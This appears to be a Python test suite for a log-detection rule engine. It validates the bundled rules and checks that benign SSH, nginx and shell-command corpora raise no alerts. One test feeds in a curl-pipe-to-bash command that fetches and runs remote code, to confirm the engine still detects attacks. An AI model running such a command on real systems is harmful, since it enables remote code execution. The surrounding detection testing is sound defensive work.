"""Every bundled rule must validate cleanly, pass its own tests and stay
quiet on a benign synthetic corpus."""

import glob
import os
import re
import unittest

from detectlite.engine import Engine
from detectlite.events import Event, YearTracker, parse_auth_line, parse_nginx_line
from detectlite.lint import lint_paths
from detectlite.rules import bundled_rules_dir, load_rules
from detectlite.ruletests import run_rule_tests

RULE_FILES = sorted(glob.glob(os.path.join(bundled_rules_dir(), "*", "*.yml")))
ALL_RULES, LOAD_PROBLEMS = load_rules([bundled_rules_dir()])


class BundledRuleSetTests(unittest.TestCase):
    def test_at_least_thirty_rules(self):
        self.assertGreaterEqual(len(RULE_FILES), 30)
        self.assertEqual(len(ALL_RULES), len(RULE_FILES))

    def test_loads_without_problems(self):
        self.assertEqual([str(p) for p in LOAD_PROBLEMS], [])

    def test_ids_are_unique(self):
        ids = [r.id for r in ALL_RULES]
        self.assertEqual(len(ids), len(set(ids)))

    def test_every_rule_has_tests_tags_and_falsepositives(self):
        for rule in ALL_RULES:
            with self.subTest(rule=rule.title):
                self.assertTrue(rule.tests.get("match"))
                self.assertTrue(rule.tests.get("nomatch"))
                self.assertTrue(rule.attack.tactics)
                self.assertTrue(rule.falsepositives)

    def test_no_email_addresses_or_real_ips(self):
        email = re.compile(r"[\w.+-]+@[\w-]+\.[\w.-]+")
        ipv4 = re.compile(r"\b(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.\d{1,3}\b")
        doc_nets = {("192", "0", "2"), ("198", "51", "100"), ("203", "0", "113")}
        for path in RULE_FILES:
            with open(path, encoding="utf-8") as fh:
                text = fh.read()
            with self.subTest(path=os.path.basename(path)):
                self.assertEqual([m for m in email.findall(text) if not m.endswith("example.test")], [])
                for m in ipv4.finditer(text):
                    self.assertIn(m.groups(), doc_nets | {("10", "0", "0")}, m.group(0))


def _make_validate_test(path):
    def test(self):
        messages, rules = lint_paths([path])
        bad = [f"{m.severity} {m.code} {m.message}" for m in messages if m.severity in ("error", "warning")]
        if any(m.code == "DL085" for m in messages):  # sequence refs resolve only in the full set
            bad = [b for b in bad if "DL085" not in b]
        self.assertEqual(bad, [])
    return test


def _make_examples_test(path):
    def test(self):
        target = [r for r in ALL_RULES if os.path.samefile(r.path, path)]
        self.assertEqual(len(target), 1)
        results = run_rule_tests(ALL_RULES, only=target)
        self.assertTrue(results)
        failures = [f"{r.kind} #{r.index}: {r.message}" for r in results if not r.passed]
        self.assertEqual(failures, [])
    return test


class BundledRuleValidateTests(unittest.TestCase):
    """One validation test per bundled rule file (generated below)."""


class BundledRuleExampleTests(unittest.TestCase):
    """One embedded-examples test per bundled rule file (generated below)."""


for _path in RULE_FILES:
    _name = os.path.splitext(os.path.basename(_path))[0]
    setattr(BundledRuleValidateTests, f"test_validates_{_name}", _make_validate_test(_path))
    setattr(BundledRuleExampleTests, f"test_examples_{_name}", _make_examples_test(_path))


def benign_auth_lines():
    lines = []
    users = ["alice", "bob", "carol", "deploy"]
    for i in range(60):
        user = users[i % len(users)]
        ip = f"198.51.100.{10 + i % 5}"
        hh, mm = 8 + i // 30, (i * 2) % 60
        lines.append(f"Nov 15 {hh:02d}:{mm:02d}:01 web01 sshd[{2000 + i}]: Accepted publickey for {user} from {ip} port {50000 + i} ssh2: ED25519 SHA256:example")
        lines.append(f"Nov 15 {hh:02d}:{mm:02d}:01 web01 sshd[{2000 + i}]: pam_unix(sshd:session): session opened for user {user}(uid=1000) by (uid=0)")
    lines += [
        "Nov 15 09:00:00 web01 sshd[3000]: Failed password for alice from 198.51.100.10 port 50999 ssh2",
        "Nov 15 09:00:05 web01 sshd[3000]: Accepted password for alice from 198.51.100.10 port 50999 ssh2",
        "Nov 15 09:10:00 web01 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt update",
        "Nov 15 09:11:00 web01 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx",
        "Nov 15 09:12:00 web01 sudo:      bob : TTY=pts/1 ; PWD=/srv/app ; USER=postgres ; COMMAND=/usr/bin/psql -c select 1",
        "Nov 15 09:13:00 web01 sudo:    carol : TTY=pts/2 ; PWD=/home/carol ; USER=root ; COMMAND=/usr/bin/tail -n 100 /var/log/syslog",
        "Nov 15 09:14:00 web01 sudo: pam_unix(sudo:session): session opened for user root(uid=0) by alice(uid=1000)",
        "Nov 15 09:15:00 web01 su[4000]: pam_unix(su:session): session opened for user postgres(uid=113) by bob(uid=1001)",
        "Nov 15 09:16:00 web01 passwd[4100]: pam_unix(passwd:chauthtok): password changed for carol",
        "Nov 15 09:17:00 web01 groupadd[4200]: new group: name=appdata, GID=1050",
        "Nov 15 09:18:00 web01 usermod[4300]: add 'carol' to group 'appdata'",
        "Nov 15 09:20:00 web01 CRON[4400]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)",
        "Nov 15 09:21:00 web01 sshd[500]: Server listening on 0.0.0.0 port 22.",
    ]
    return lines


def benign_nginx_lines():
    lines = []
    pages = ["/", "/about", "/blog/hello-world", "/static/app.js", "/static/site.css", "/search?q=union+station",
             "/products?page=2&sort=price", "/api/items?id=42", "/blog/selecting-a-password-manager", "/docs/v1.2/index.html"]
    ua = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
    for i in range(200):
        ip = f"198.51.100.{20 + i % 7}"
        path = pages[i % len(pages)]
        status = 200 if i % 23 else 404
        mm, ss = (i // 60) % 60, i % 60
        lines.append(f'{ip} - - [15/Nov/2026:11:{mm:02d}:{ss:02d} +0000] "GET {path} HTTP/1.1" {status} 512 '
                     f'"https://www.example.com/" "{ua}"')
    lines.append(f'198.51.100.21 - - [15/Nov/2026:11:30:00 +0000] "POST /wp-login.php HTTP/1.1" 302 0 "-" "{ua}"')
    lines.append(f'198.51.100.21 - - [15/Nov/2026:11:30:01 +0000] "GET /favicon.ico HTTP/1.1" 404 0 "-" "{ua}"')
    lines.append('198.51.100.22 - - [15/Nov/2026:11:31:00 +0000] "GET /health HTTP/1.1" 200 2 "-" "kube-probe/1.30"')
    return lines


BENIGN_COMMANDS = [
    "ls -la /srv/app", "git pull --ff-only", "systemctl status nginx", "systemctl restart nginx", "apt-get upgrade -y",
    "python3 manage.py migrate", "tar czf /backup/srv.tgz /srv/app", "curl -o release.tar.gz https://example.com/r.tar.gz",
    "ssh-keygen -t ed25519 -f /home/alice/.ssh/id_ed25519", "chmod 644 /srv/app/config.yml", "chmod 600 /home/alice/.ssh/id_rsa",
    "crontab -l", "journalctl -u nginx --since today", "docker ps", "grep -r TODO src/", "tail -f /var/log/nginx/access.log",
    "echo 'export PATH=$PATH:/opt/bin' >> /home/alice/.bashrc", "cat /etc/os-release", "id alice", "groups bob",
    "modprobe br_netfilter", "iptables -L -n", "ufw status", "cp /etc/nginx/nginx.conf /tmp/nginx.conf.bak",
    "rsync -a /srv/app/ /backup/app/", "make test", "kubectl get pods", "openssl x509 -in cert.pem -noout -dates",
    "cat /home/alice/.ssh/id_rsa.pub", "base64 -d backup.b64 > backup.tar", "echo deployed >> /var/log/deploy.log",
]


class BenignCorpusTests(unittest.TestCase):
    def run_corpus(self, events):
        engine = Engine(ALL_RULES)
        alerts = list(engine.run(events))
        return [f"{a.rule.title} @ {a.source}:{a.line}" for a in alerts]

    def test_benign_auth_log_is_quiet(self):
        years = YearTracker(2026)
        events = []
        for i, line in enumerate(benign_auth_lines(), 1):
            fields, ts = parse_auth_line(line, years)
            events.append(Event(fields, ts, "auth.log", i, {"product": "linux", "service": "auth"}))
        self.assertEqual(self.run_corpus(events), [])

    def test_benign_access_log_is_quiet(self):
        events = []
        for i, line in enumerate(benign_nginx_lines(), 1):
            fields, ts = parse_nginx_line(line)
            events.append(Event(fields, ts, "access.log", i, {"product": "nginx", "category": "webserver"}))
        self.assertEqual(self.run_corpus(events), [])

    def test_benign_command_lines_are_quiet(self):
        events = [Event({"CommandLine": c, "Image": "/usr/bin/" + c.split()[0], "User": "alice"}, 1794736801.0 + i,
                        "process.jsonl", i, {"product": "linux", "category": "process_creation"})
                  for i, c in enumerate(BENIGN_COMMANDS, 1)]
        self.assertEqual(self.run_corpus(events), [])

    def test_attack_corpus_is_detected(self):
        # sanity check that the quiet result above is not caused by a broken engine
        events = [Event({"CommandLine": "curl -s http://203.0.113.10/x | bash"}, None, "p", 1, {})]
        self.assertEqual(len(self.run_corpus(events)), 1)


if __name__ == "__main__":
    unittest.main()
